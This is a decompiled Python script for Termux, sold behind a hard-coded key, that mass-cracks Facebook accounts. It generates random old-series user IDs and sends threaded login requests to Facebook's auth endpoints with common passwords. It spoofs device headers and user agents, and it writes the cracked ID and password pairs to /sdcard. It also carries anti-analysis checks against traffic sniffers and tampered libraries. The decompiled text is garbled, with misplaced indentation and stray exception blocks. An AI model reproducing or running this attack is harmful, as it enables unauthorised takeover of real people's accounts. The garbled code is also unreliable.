# Decode By Error x Ethan

global loop  # inserted
import os
import re
import time
import uuid
import hashlib
import random
import string
import requests
import sys
import json
import urllib
from bs4 import BeautifulSoup
from random import randint as rr
from concurrent.futures import ThreadPoolExecutor as tred
from os import system
from datetime import datetime
import os
import sys
import subprocess
import shutil
import time
channel_link = 'https://youtube.com/@rajacloner420?si=rxBw4eblhE1gfo6b'
approved_keys = ['RAJA KING 420 9K']
GREEN = '[1;32m'
RESET = '[0m'
MAX_ATTEMPTS = 3
COOLDOWN_SECONDS = 8

def clear_screen():
    os.system('clear')

def open_link(url):
    if shutil.which('termux-open-url'):
        subprocess.run(['termux-open-url', url], check=False)
    else:  # inserted
        if shutil.which('xdg-open'):
            subprocess.run(['xdg-open', url], check=False)
        else:  # inserted
            subprocess.run(['am', 'start', '-a', 'android.intent.action.VIEW', '-d', url], check=False)

def normalize(s):
    """\n    Normalize string for comparison:\n    - strip leading/trailing whitespace\n    - collapse multiple internal spaces to single\n    - lower-case for case-insensitive compare\n    """  # inserted
    if s is None:
        return ''
    return ' '.join(s.split()).lower()
approved_normalized = {normalize(k) for k in approved_keys}

def first_step():
    clear_screen()
    print('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
    print(f'     {GREEN}💎✨ ⟦ 𝙊𝙉𝙇𝙔 𝙁𝙊𝙍 𝙑𝙄𝙋 & 𝙋𝘼𝙄𝘿 𝙐𝙎𝙀𝙍𝙎 ⟧ ✨💎{RESET}')
    print('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n')
    print(f'{GREEN} THIS TOOL IS PAID ✅ {RESET}\n')
    print('Please open the admin/channel on WhatsApp first and then get the key.\n')
    print(f'Channel link: {channel_link}\n')
    if not channel_link.startswith('http://') and (not channel_link.startswith('https://')):
        print('Invalid link format — URL must start with http/https.')
    else:  # inserted
        try:
            open_link(channel_link)
            print('Tried to open the channel. If WhatsApp doesn\'t open automatically, check manually.')
        except Exception as e:
            pass  # postinserted
    else:  # inserted
        pass  # postinserted
    input('\nPress Enter when you\'re ready...')
            print(f'Error while opening link: {e}')

def check_key():
    attempts = 0
    while attempts < MAX_ATTEMPTS:
        user_key = input('\nEnter your key (visible): ')
        user_norm = normalize(user_key)
        if user_norm in approved_normalized:
            print(f'\n{GREEN}Key approved! Script is running...{RESET}\n')
            return True
        attempts += 1
        remaining = MAX_ATTEMPTS - attempts
        print(f'\n{GREEN}Invalid key! Attempts left: {remaining}{RESET}')
    print(f'\n[!] Too many wrong attempts. Wait {COOLDOWN_SECONDS} seconds.')
    time.sleep(COOLDOWN_SECONDS)
    sys.exit(1)
if __name__ == '__main__':
    first_step()
    check_key()
    print('>>> Tool Successfully Unlocked <<<')
modules = ['requests', 'urllib3', 'mechanize', 'rich']
for module in modules:
    try:
        __import__(module)
        except ImportError:
            pass  # postinserted
else:  # inserted
    from requests.exceptions import ConnectionError
    from requests import api, models, sessions
    requests.urllib3.disable_warnings()
    os.system('clear')
    print(' [38;5;46mPLEASE WAITE....')
    os.system('xdg-open ')
    os.system('pip uninstall requests chardet urllib3 idna certifi -y;pip install chardet urllib3 idna certifi requests')
    os.system('pip install httpx pip install beautifulsoup4')
    os.system('xdg-open ')
    print('loading Modules ...\n')
    os.system('clear')
    print(' [38;5;46mRAJA SERVER SUCCESSFUL LOGIN....')
    os.system('xdg-open https://whatsapp.com/channel/0029Vb6MP4AEKyZKn4g8az12')
    try:
        api_body = open(api.__file__, 'r').read()
        models_body = open(models.__file__, 'r').read()
        session_body = open(sessions.__file__, 'r').read()
        word_list = ['print', 'lambda', 'zlib.decompress']
        for word in word_list:
            if word in api_body or word in models_body or word in session_body:
                exit()
except:
    pass

        class sec:
            """\n    A security class to detect debugging and packet sniffing tools.\n    """

            def __init__(self):
                self.__module__ = __name__
                self.__qualname__ = 'sec'
                paths = ['/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/sessions.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/api.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/models.py']
                for path in paths:
                    if 'print' in open(path, 'r').read():
                        self.fuck()
                if os.path.exists('/storage/emulated/0/x8zs/app_icon/com.guoshi.httpcanary.png'):
                    self.fuck()
                if os.path.exists('/storage/emulated/0/Android/data/com.guoshi.httpcanary'):
                    self.fuck()

            def fuck(self):
                """\n        Terminates the script if tampering is detected.\n        """  # inserted
                print(' [1;32m Congratulations ! ')
                self.linex()
                exit()

            def linex(self):
                print('[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
        method = []
        oks = []
        cps = []
        loop = 0
        user = []
        X = '[1;37m'
        rad = '[38;5;196m'
        G = '[38;5;46m'
        Y = '[38;5;220m'
        PP = '[38;5;203m'
        RR = '[38;5;196m'
        GS = '[38;5;40m'
        W = '[1;37m'

        def windows():
            """\n    Generates a random Windows User-Agent string.\n    """  # inserted
            aV = str(random.choice(range(10, 20)))
            A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
            bV = str(random.choice(range(1, 36)))
            bx = str(random.choice(range(34, 38)))
            bz = f'5{bx}.{bV}'
            B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
            cV = str(random.choice(range(1, 36)))
            cx = str(random.choice(range(34, 38)))
            cz = f'5{cx}.{cV}'
            C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
            D = f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.{str(random.choice(range(1, 7120)))}.0 Safari/537.36'
            return random.choice([A, B, C, D])

        def window1():
            """\n    Generates another variant of a random Windows User-Agent string.\n    """  # inserted
            aV = str(random.choice(range(10, 20)))
            A = f'Mozilla/5.0 (Windows; U; Windows NT {random.choice(range(6, 11))}.0; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.0 Safari/534.{aV}'
            bV = str(random.choice(range(1, 36)))
            bx = str(random.choice(range(34, 38)))
            bz = f'5{bx}.{bV}'
            B = f"Mozilla/5.0 (Windows NT {random.choice(range(6, 11))}.{random.choice(['0', '1'])}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.{random.choice(range(50, 200))} Safari/{bz}"
            cV = str(random.choice(range(1, 36)))
            cx = str(random.choice(range(34, 38)))
            cz = f'5{cx}.{cV}'
            C = f"Mozilla/5.0 (Windows NT 6.{random.choice(['0', '1', '2'])}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.{random.choice(range(50, 200))} Safari/{cz}"
            latest_build = rr(6000, 9000)
            latest_patch = rr(100, 200)
            D = f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
            return random.choice([A, B, C, D])
        sys.stdout.write(']2;𓆩【KING】𓆪 \a')

        def ____banner____():
            """\n    Displays the main banner and tool information.\n    """  # inserted
            if 'win' in sys.platform:
                os.system('cls')
            else:  # inserted
                os.system('clear')

        def ____banner____():
            if 'win' in sys.platform:
                os.system('cls')
            else:  # inserted
                os.system('clear')
            print('[1;32m\n        \n   \n[1;93m       ########     ###          ##    ###    \n[1;92m       ##     ##   ## ##         ##   ## ##   \n[1;93m       ##     ##  ##   ##        ##  ##   ##  \n[1;92m       ########  ##     ##       ## ##     ## \n[1;93m       ##   ##   ######### ##    ## ######### \n[1;92m       ##    ##  ##     ## ##    ## ##     ## \n[1;93m       ##     ## ##     ##  ######  ##     ##  \n[1;32m______________________________________________\n[1;97m[[1;96m*[1;97m] [1;93mAUTHOR      [1;96m: [1;93mRAJA CLONER 420 YOUTUBER\n[1;97m[[1;96m*[1;97m] [1;93mOWNER       [1;96m: [1;93mTAYYAB KHAN X RAJA CLONER \n[1;97m[[1;96m*[1;97m] [1;93mFACEBOOK    [1;96m: [1;93mRAJA CLONER\n[1;97m[[1;96m*[1;97m] [1;93mWHATSSAP    [1;96m: [1;93mR C 4  OLD  COMMAND\n[1;32m______________________________________________\n[0m')

        def creationyear(uid):
            """\n    Estimates the Facebook account creation year based on the UID.\n    """  # inserted
            if len(uid) == 15:
                if uid.startswith('1000000000'):
                    return '2009'
                if uid.startswith('100000000'):
                    return '2009'
                if uid.startswith('10000000'):
                    return '2009'
                if uid.startswith(('1000000', '1000001', '1000002', '1000003', '1000004', '1000005')):
                    return '2009'
                if uid.startswith(('1000006', '1000007', '1000008', '1000009')):
                    return '2010'
                if uid.startswith('100001'):
                    return '2010'
                if uid.startswith(('100002', '100003')):
                    return '2011'
                if uid.startswith('100004'):
                    return '2012'
                if uid.startswith(('100005', '100006')):
                    return '2013'
                if uid.startswith(('100007', '100008')):
                    return '2014'
                if uid.startswith('100009'):
                    return '2015'
                if uid.startswith('10001'):
                    return '2016'
                if uid.startswith('10002'):
                    return '2017'
                if uid.startswith('10003'):
                    return '2018'
                if uid.startswith('10004'):
                    return '2019'
                if uid.startswith('10005'):
                    return '2020'
                if uid.startswith('10006'):
                    return '2021'
                if uid.startswith('10009'):
                    return '2023'
                if uid.startswith(('10007', '10008')):
                    return '2022'
                return ''
            if len(uid) in [9, 10]:
                return '2008'
            if len(uid) == 8:
                return '2007'
            if len(uid) == 7:
                return '2006'
            if len(uid) == 14 and uid.startswith('61'):
                return '2024'
            return ''

        def clear():
            os.system('clear')

        def linex():
            print('[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')

        def BNG_71_():
            """\n    Main menu function.\n    """  # inserted
            ____banner____()
            print('       [1;97m[[1;96mA[1;97m] [1;93mOLD CLONE')
            linex()
            __Jihad__ = input(f'       [1;97m[[1;96m*[1;97m] [1;93mCHOICE  {W}: {Y}')
            if __Jihad__ in ['A', 'a', '01', '1']:
                old_clone()
                return
            print(f'\n    {rad}Choose Valid Option... ')
            time.sleep(2)
            BNG_71_()

        def old_clone():
            """\n    Menu for selecting old account cloning type.\n    """  # inserted
            ____banner____()
            print('       [1;97m[[1;96mA[1;97m] [1;93mALL SERIES')
            linex()
            print('       [1;97m[[1;96mB[1;97m] [1;93m100003/4 SERIES')
            linex()
            print('       [1;97m[[1;96mC[1;97m] [1;93m2009 series')
            linex()
            _input = input(f'       [1;97m[[1;96m*[1;97m] [1;93mCHOICE  {W}: {Y}')
            if _input in ['A', 'a', '01', '1']:
                old_One()
                return
            if _input in ['B', 'b', '02', '2']:
                old_Tow()
            else:  # inserted
                if _input in ['C', 'c', '03', '3']:
                    old_Tree()
                else:  # inserted
                    print(f'\n[×]{rad} Choose Value Option... ')
                    BNG_71_()

        def old_One():
            """\n    Cloning method for accounts from 2010-2014.\n    """  # inserted
            user = []
            ____banner____()
            print(f'       [1;97m[[1;96m*[1;97m] [1;93mOld Code {Y}:{G} 2010-2014')
            ask = input(f'       [1;97m[[1;96m*[1;97m] [1;93mSELECT {Y}:{G} ')
            linex()
            ____banner____()
            print(f'       [1;97m[[1;96m*[1;97m] [1;93mEXAMPLE {Y}:{G} 20000 / 30000 / 99999')
            limit = input(f'       [1;97m[[1;96m*[1;97m] [1;93mSELECT {Y}:{G} ')
            linex()
            star = '10000'
            for _ in range(int(limit)):
                data = str(random.choice(range(1000000000, 1999999999 if ask == '1' else 4999999999)))
                user.append(data)
            print('        [1;97m[[1;96mA[1;97m] [1;93mMETHOD 1')
            print('        [1;97m[[1;96m*[1;97m] [1;93mMETHOD 2 NOT WORKING')
            linex()
            meth = input(f'       [1;97m[[1;96m*[1;97m] [1;93mCHOICE {W}(A/B): {Y}').strip().upper()
            with tred(max_workers=30) as pool:
                ____banner____()
                print(f'       [1;97m[[1;96m*[1;97m] [1;93mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
                print(f'       [1;97m[[1;96m*[1;97m] [1;93mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
                linex()
                for mal in user:
                    uid = star + mal
                    if meth == 'A':
                        pool.submit(login_1, uid)
                    else:  # inserted
                        if meth == 'B':
                            pool.submit(login_2, uid)
                        else:  # inserted
                            print(f'    {rad}[!] INVALID METHOD SELECTED')
                            break

        def old_Tow():
            """\n    Cloning method for accounts with specific prefixes.\n    """  # inserted
            user = []
            ____banner____()
            print(f'       [1;97m[[1;96m*[1;97m] [1;93mOLD CODE {Y}:{G} 2010-2014')
            ask = input(f'       [1;97m[[1;96m*[1;97m] [1;93mSELECT {Y}:{G} ')
            linex()
            ____banner____()
            print(f'       [1;97m[[1;96m*[1;97m] [1;93mEXAMPLE {Y}:{G} 20000 / 30000 / 99999')
            limit = input(f'       [1;97m[[1;96m*[1;97m] [1;93mSELECT {Y}:{G} ')
            linex()
            prefixes = ['100003', '100004']
            for _ in range(int(limit)):
                prefix = random.choice(prefixes)
                suffix = ''.join(random.choices('0123456789', k=9))
                uid = prefix + suffix
                user.append(uid)
            print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMETHOD A')
            print('        [1;97m[[1;96m*[1;97m] [1;93mMETHOD 2 NOT WORKING')
            linex()
            meth = input(f'       [1;97m[[1;96m*[1;97m] [1;93mCHOICE {W}(A/B): {Y}').strip().upper()
            with tred(max_workers=30) as pool:
                ____banner____()
                print(f'       [1;97m[[1;96m*[1;97m] [1;93mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
                print(f'       [1;97m[[1;96m*[1;97m] [1;93mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
                linex()
                for uid in user:
                    if meth == 'A':
                        pool.submit(login_1, uid)
                    else:  # inserted
                        if meth == 'B':
                            pool.submit(login_2, uid)
                        else:  # inserted
                            print(f'    {rad}[!] INVALID METHOD SELECTED')
                            break

        def old_Tree():
            """\n    Cloning method for accounts from 2009-2010.\n    """  # inserted
            user = []
            ____banner____()
            print(f'       [1;97m[[1;96m*[1;97m] [1;93mOLD CODE {Y}:{G} 2009-2010')
            ask = input(f'       [1;97m[[1;96m*[1;97m] [1;93mSELECT {Y}:{G} ')
            linex()
            ____banner____()
            print(f'       [1;97m[[1;96m*[1;97m] [1;93mEXAMPLE {Y}:{G} 20000 / 30000 / 99999')
            limit = input(f'       [1;97m[[1;96m*[1;97m] [1;93mTOTAL ID COUNT {Y}:{G} ')
            linex()
            prefix = '1000004'
            for _ in range(int(limit)):
                suffix = ''.join(random.choices('0123456789', k=8))
                uid = prefix + suffix
                user.append(uid)
            print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMETHOD A')
            print('        [1;97m[[1;96m*[1;97m] [1;93mMETHOD 2 NOT WORKING')
            linex()
            meth = input(f'       [1;97m[[1;96m*[1;97m] [1;93mCHOICE {W}(A/B): {Y}').strip().upper()
            with tred(max_workers=30) as pool:
                ____banner____()
                print(f'       [1;97m[[1;96m*[1;97m] [1;93mTOTAL ID FROM CRACK {Y}: {G}{limit}{W}')
                print(f'       [1;97m[[1;96m*[1;97m] [1;93mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
                linex()
                for uid in user:
                    if meth == 'A':
                        pool.submit(login_1, uid)
                    else:  # inserted
                        if meth == 'B':
                            pool.submit(login_2, uid)
                        else:  # inserted
                            print(f'    {rad}[!] INVALID METHOD SELECTED')
                            break

        def login_1(uid):
            """\n    Login attempt method 1.\n    """  # inserted
            global loop  # inserted
            session = requests.session()
            try:
                sys.stdout.write(f'\r\r[1;37m>[38;5;196m+[1;37m<[38;5;196m([1;37mKING-M1[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;196m([38;5;192m{loop}[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;196m([1;37mOK[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;196m([38;5;192m{len(oks)}[38;5;196m)')
                sys.stdout.flush()
                for pw in ['123456', '1234567', '12345678', '123456789']:
                    data = {'adid': str(uuid.uuid4()), 'format': 'json', 'device_id': str(uuid.uuid4()), 'cpl': 'true', 'family_device_id': str(uuid.uuid4()), 'credentials_type': 'device_based_login_password', 'error_detail_type': 'button_with_disabled', 'source': 'device_based_login', 'email': str(uid), 'password': str(pw), 'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32', 'generate_session_cookies': '1', 'meta_inf_fbmeta': '', 'advertiser_id': str(uuid.uuid4()), 'currently_logged_in_userid': '0', 'locale': 'en_US', 'client_country_code': 'US', 'auth.login': {'method': 'authenticate', 'fb_api_req_friendly_name': 'com.facebook.account.login.protocol.Fb4aAuthHandler', 'fb_api_caller_class': '882a8490361da98702bf97a021ddc14d'}}
                    headers = {'User-Agent': window1(), 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'graph.facebook.com', 'X-FB-Net-HNI': '25227', 'X-FB-SIM-HNI': '29752', 'X-FB-Connection-Type': 'MOBILE.LTE', 'X-Tigon-Is-Retry': 'False', 'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;', 'x-fb-device-group': '5120', 'X-FB-Friendly-Name': 'ViewerReactionsMutation', 'X-FB-Request-Analytics-Tags': 'graphservice', 'X-FB-HTTP-Engine': 'Liger', 'X-FB-Client-IP': 'True', 'X-FB-Server-Cluster': 'True', 'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62'}
                    res = session.post('https://b-graph.facebook.com/auth/login', data=data, headers=headers, allow_redirects=False).json()
                    if 'session_key' in res:
                        print(f'\r\r[1;37m>[38;5;196m├Ч[1;37m<[38;5;196m([1;37mKING[38;5;196m) [1;97m= [38;5;46m{uid} [1;97m= [38;5;46m{pw} [1;97m= [38;5;45m{creationyear(uid)}')
                        open('/sdcard/KING-OLD-M1-OK.txt', 'a').write(f'{uid}|{pw}\n')
                        oks.append(uid)
                        break
                    if 'www.facebook.com' in res.get('error', {}).get('message', ''):
                        pass  # postinserted
            except Exception:
                        print(f'\r\r[1;37m>[38;5;196m├Ч[1;37m<[38;5;196m([1;37mKING[38;5;196m) [1;97m= [38;5;46m{uid} [1;97m= [38;5;46m{pw} [1;97m= [38;5;45m{creationyear(uid)}')
                        open('/sdcard/KING-OLD-M1-OK.txt', 'a').write(f'{uid}|{pw}\n')
                        oks.append(uid)
                        break
                loop += 1
                    time.sleep(5)

        def login_2(uid):
            """\n    Login attempt method 2.\n    """  # inserted
            sys.stdout.write(f'\r\r[1;37m>[38;5;196m+[1;37m<[38;5;196m([1;37mKING-M2[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;196m([38;5;192m{loop}[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;196m([1;37mOK[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;196m([38;5;192m{len(oks)}[38;5;196m)')
            for pw in ['123456', '123123', '1234567', '12345678', '123456789']:
                try:
                    with requests.Session() as session:
                        pass  # postinserted
                except Exception as e:
                        headers = {'x-fb-connection-bandwidth': str(rr(20000000, 29999999)), 'x-fb-sim-hni': str(rr(20000, 40000)), 'x-fb-net-hni': str(rr(20000, 40000)), 'x-fb-connection-quality': 'EXCELLENT', 'x-fb-connection-type': 'cell.CTRadioAccessTechnologyHSDPA', 'user-agent': window1(), 'content-type': 'application/x-www-form-urlencoded', 'x-fb-http-engine': 'Liger'}
                        url = f'https://b-api.facebook.com/method/auth.login?format=json&email={str(uid)}&password={str(pw)}&credentials_type=device_based_login_password&generate_session_cookies=1&error_detail_type=button_with_disabled&source=device_based_login&meta_inf_fbmeta=%20¤tly_logged_in_userid=0&method=GET&locale=en_US&client_country_code=US&fb_api_caller_class=com.facebook.fos.headersv2.fb4aorca.HeadersV2ConfigFetchRequestHandler&access_token=350685531728|62f8ce9f74b12f84c123cc23437a4a32&fb_api_req_friendly_name=authenticate&cpl=true'
                        po = session.get(url, headers=headers).json()
                        if 'session_key' in str(po):
                            print(f'\r\r[1;37m>[38;5;196m├Ч[1;37m<[38;5;196m([1;37mKING[38;5;196m) [1;97m= [38;5;46m{uid} [1;97m= [38;5;46m{pw} [1;97m= [38;5;45m{creationyear(uid)}')
                            open('/sdcard/KING-OLD-M2-OK.txt', 'a').write(f'{uid}|{pw}\n')
                            oks.append(uid)
                            break
                        if 'session_key' in po:
                            print(f'\r\r[1;37m>[38;5;196m├Ч[1;37m<[38;5;196m([1;37mKING[38;5;196m) [1;97m= [38;5;46m{uid} [1;97m= [38;5;46m{pw} [1;97m= [38;5;45m{creationyear(uid)}')
                            open('/sdcard/KING-OLD-M2-OK.txt', 'a').write(f'{uid}|{pw}\n')
                            oks.append(uid)
                            break
            loop += 1
                pass
        if __name__ == '__main__':
            BNG_71_()
        os.system(f'pip install {module}')